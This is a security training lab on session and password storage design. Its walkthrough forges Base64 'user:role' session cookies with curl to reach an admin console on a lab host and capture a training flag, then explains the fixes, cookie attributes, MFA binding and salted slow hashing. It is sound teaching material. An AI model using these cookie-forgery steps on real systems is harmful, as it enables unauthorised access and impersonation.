# Secure Authentication: Sessions, MFA, and Password Storage

## Before You Begin

- [ ] You have the exercise panel open
- [ ] You can sign in to the practice portal
- [ ] You can open browser developer tools, or use `curl`
- [ ] You will use only the fictional demo account
- [ ] You will not paste a real password or session cookie anywhere

!!! note "A login is not a session design"
    A portal can check a password correctly and still trust a session cookie
    that the user can edit. This lab separates those two ideas.

## Scenario

A community centre has a new staff portal. Volunteers sign in to check
schedules and reports. The administrator account has MFA enabled, but the
developer shipped a debug session format and the server trusts the role written
in the cookie.

You have the demo staff account. Your job is to see whether you can reach the
admin console, recover the training token, and explain why MFA did not stop you.

## Background

| Term | Meaning |
|---|---|
| **Authentication** | Proving who you are, usually with a password, passkey, or MFA. |
| **Authorization** | Deciding what that identity may do. |
| **Session** | The server's record that you signed in, usually referenced by a cookie. |
| **Cookie attributes** | `HttpOnly`, `Secure`, and `SameSite` limit how a cookie is exposed and sent. |
| **Password hash** | A one-way transformation used to check a password without storing it. |

A fast hash such as MD5 or SHA-1 is designed to be quick. That is useful for
checksums and terrible for passwords. Password storage needs a slow, salted
hash such as Argon2id, bcrypt, or scrypt.

## Walkthrough

### Step 1: Sign in

Open the exercise page and use the demo account shown there:

```text
amara / Library2026!
```

After signing in, the portal shows a dashboard and your session cookie.

### Step 2: Inspect the cookie

In the browser, open developer tools and find the `session` cookie under
**Application** or **Storage**. With `curl`:

```bash
curl -i -X POST \
  -d 'user=amara&password=Library2026!' \
  http://identity-auth.lab:8080/login
```

Look for the `Set-Cookie` header. The cookie has no `HttpOnly`, `Secure`, or
`SameSite` attribute. That is one problem. The bigger problem is what the value
means.

### Step 3: Decode the session value

The cookie is Base64. Decode it:

```bash
echo 'YW1hcmE6c3RhZmY=' | base64 -d
```

You should see:

```text
amara:staff
```

The cookie is not a random session identifier. It is a username and role that
the client can read and change.

### Step 4: Change the role, not the identity

Keep `amara` as the user and change only the role:

```bash
printf 'amara:admin' | base64
```

Send the new value:

```bash
curl -s -H 'Cookie: session=YW1hcmE6YWRtaW4=' \
  http://identity-auth.lab:8080/admin
```

### Step 5: Change the identity too

Now change both fields:

```bash
printf 'admin:admin' | base64
```

```bash
curl -s -H 'Cookie: session=YWRtaW46YWRtaW4=' \
  http://identity-auth.lab:8080/admin
```

Compare the two results.

- `amara:admin` tests **privilege escalation**: the same user claims a role
  they were not granted.
- `admin:admin` tests **impersonation**: the client invents a different user.

Both cross a trust boundary, but they are different failures. Record which one
the portal accepted and what that tells you about how it looks up the user and
the role. The portal's behaviour is the evidence, not the assumption that both
must work.

### Step 6: Recover the token

If the admin console opens, copy the `OCR{...}` training token into the flag
box.

### Step 7: Explain why MFA did not help

MFA was checked when the administrator signed in. It was **not** checked when a
request arrived with a cookie claiming to be an administrator. The server
trusted the claim. That is the core failure.

MFA cannot compensate for a session whose integrity or authorization is broken.
A secure design binds the authentication assurance to a trustworthy session and
enforces authorization on the server for every request. Sensitive actions may
also require step-up authentication or re-authentication.

## Which of These Are Problems?

Compare the session values you have seen:

```text
amara:staff
amara:admin
admin:admin
```

Mark each statement:

| Statement | Problem? | Why |
|---|---|---|
| Role stored client-side | Yes | The client can read and change the role; the server has no independent record. |
| No server session lookup | Yes | A cookie is accepted without checking a server-side session, user, or role. |
| Predictable structure | Yes | `user:role` is guessable and easy to forge; it is not a random identifier. |
| No integrity validation | Yes | Nothing signs or authenticates the cookie, so any value is accepted. |

**All of them are problems.** A better Base64 alphabet, a longer username, or a
secret-looking role name would not fix the architecture. The fix is a
server-side session with an opaque identifier, integrity protection, and an
authorization check on every request.

## Concept Check

??? question "Which of these are problems with the session design?"
    A. The role is stored client-side only.  
    B. There is no server-side session lookup only.  
    C. The structure is predictable only.  
    D. All of the above.

    **Correct answer: D.** Each issue is real, and they compound. The client can
    edit the role, the server does not check a session record, the format is
    guessable, and there is no integrity validation.

## Cookie Attributes Limit Different Threats

The missing attributes are separate controls, not one control:

| Attribute | What it limits | What it does not stop |
|---|---|---|
| `HttpOnly` | JavaScript reading the cookie through `document.cookie` | Replay by anyone who already has a copy of the value |
| `Secure` | Sending the cookie over plain HTTP | Replay over HTTPS with a stolen value |
| `SameSite` | Sending the cookie on cross-site requests, which helps against CSRF | Replay from the same site or by a client that already holds the cookie |

None of them makes a stolen or forged session value trustworthy. They reduce
exposure; a server-side session record and an authorization check are what make
the session meaningful.

## What Just Happened?

- The session cookie contained authorization data, not just an identifier.
- The client could change the role and the server accepted it.
- The cookie lacked `HttpOnly`, `Secure`, and `SameSite`.
- MFA protected one login event, not the session or the admin action.
- The password table used a fast hash, which is a separate weakness.

## The Fixes

| Problem | Fix |
|---|---|
| Client-controlled role | Store a random, opaque session ID server-side and look up the user and role on every request |
| Cookie theft | Set `HttpOnly`, `Secure`, and `SameSite`; use short lifetimes |
| Session fixation | Rotate the session ID at sign-in and after privilege changes |
| MFA bypass | Bind MFA to the session and require re-authentication for sensitive actions |
| Weak password storage | Use Argon2id, bcrypt, or scrypt with a unique salt and a tuned work factor |
| Unlimited guessing | Add rate limiting, lockout with care, and breached-password checks |

## If You Do Not Have Developer Tools

Use `curl` for the whole flow. The login request prints the cookie; the admin
request accepts the forged value. You can decode and encode Base64 with
`base64 -d` and `base64`, or with CyberChef's **From Base64** and **To Base64**
operations.

## Investigate Password Storage

The portal's password table is synthetic. Compare these three records:

| Record | Stored value | Salt | Algorithm |
|---|---|---|---|
| A | `5f4dcc3b5aa765d61d8327deb882cf99` | none | MD5 |
| B | `9f2c...` (same password as C, different output) | `amara-2026` | bcrypt |
| C | `41d8...` (same password as B, different output) | `rowan-2026` | bcrypt |

Answer:

1. Why do B and C have different values for the same password?
2. Why is record A fast to attack even if the password is long?
3. What does a unique salt prevent, and what does it not prevent?
4. Why does the work factor matter for bcrypt, scrypt, or Argon2id?
5. What would you change first in a table that still uses MD5?

A salt makes precomputed tables and identical-password comparisons useless. It
does not make a fast hash suitable; the algorithm and work factor must also be
appropriate.

## Prove the Fix

A fix is only demonstrated when you can show it rejects the attack and keeps the
legitimate path working. Write these checks:

- the legitimate `amara` session still reaches the staff pages;
- `amara:admin` is rejected;
- `admin:admin` is rejected;
- the server looks up the role from its own record, not from the cookie;
- a sensitive admin action requires a fresh authorization check.

## Analysis Questions

**1. What is the difference between authentication and authorization in this
lab?**

**2. Which of these are problems: role stored client-side, no server session
lookup, predictable structure, or no integrity validation? Why?**

**3. Why is a Base64-encoded `user:role` value not a session?**

**4. Which cookie attribute would have limited the impact of a stolen cookie?**

**5. Why did MFA not protect the admin console?**

**6. What would you store on the server to make the session trustworthy?**

**7. Why is MD5 unsuitable for password storage, even with a salt?**

**8. What would you log to detect a forged or replayed session?**

## Accessibility

- The lab works in a browser or a terminal. You can complete it with a keyboard.
- Cookie values are text. Copy and paste them instead of retyping.
- If developer tools are difficult to navigate, use the `curl` path.
- The page source contains a debug note about the session format. It is safe to
  read and does not reveal the flag.
